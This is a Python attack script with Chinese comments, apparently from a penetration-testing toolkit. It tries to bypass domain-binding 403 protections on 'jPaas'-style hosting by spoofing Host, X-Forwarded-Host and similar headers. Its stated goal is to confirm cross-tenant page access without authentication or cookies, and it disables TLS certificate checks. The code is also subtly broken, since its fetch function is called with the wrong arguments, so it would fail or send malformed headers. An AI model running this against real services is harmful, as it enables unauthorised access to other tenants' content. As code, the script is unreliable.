#!/usr/bin/env python3
"""xff_test.py — 域名绑定 403 → XFH 单头矩阵自动测试（yueluo-boost，jPaas 家族已实证）
用法: python3 xff_test.py <原403完整URL> <绑定域名>
输出: 每个头的状态码 + body 特征；200 即绕过实锤"""
import sys, urllib.request, ssl
sys.stdout.reconfigure(encoding='utf-8')
url = sys.argv[1]
bind = sys.argv[2]
ctx = ssl.create_default_context()
ctx.check_hostname = False
ctx.verify_mode = ssl.CERT_NONE

HEADERS = ['X-Forwarded-Host', 'X-Forwarded-For', 'Host', 'X-Original-Host',
           'X-Rewrite-URL', 'X-Forwarded-Server', 'X-HTTP-Host-Override', 'Forwarded']
# Forwarded 是结构化的单独构造；其余直接加头

def fetch(hname=None, hval=None):
    req = urllib.request.Request(url)
    req.add_header('User-Agent', 'Mozilla/5.0 (X11; Linux x86_64) AppleWebKit/537.36')
    if hname:
        req.add_header(hname, hval)
    try:
        with urllib.request.urlopen(req, timeout=15, context=ctx) as r:
            body = r.read()
            title = ''
            i = body.find(b'<title>')
            if i >= 0:
                title = body[i + 7:body.find(b'</title>', i)].decode('utf-8', 'replace')[:80]
            return r.status, len(body), title
    except urllib.error.HTTPError as e:
        body = e.read()
        msg = ''
        i = body.find(b'message')
        if i >= 0:
            msg = body[i:i + 60].decode('utf-8', 'replace')
        return e.code, len(body), msg
    except Exception as e:
        return 'ERR', 0, str(e)[:60]

print('[BASE] 无特殊头基线')
st, ln, ti = fetch(url)
print(f'  {st} {ln}B {ti}')
if st == 200:
    print('[!] 基线就 200，无需绕过（可能已绕过或无绑定校验）')
    sys.exit(0)

print('\n[TEST] 单头矩阵:')
for h in HEADERS:
    st, ln, ti = fetch(url, h, bind)
    flag = ' ← 绕过实锤!' if st == 200 else ''
    print(f'  {h}: {st} {ln}B {ti}{flag}')
print('\n[规约] 命中 200 后：与绑定域名的原始页面做 md5 全等对照（跨租户渲染实锤），全程零认证零 cookie')
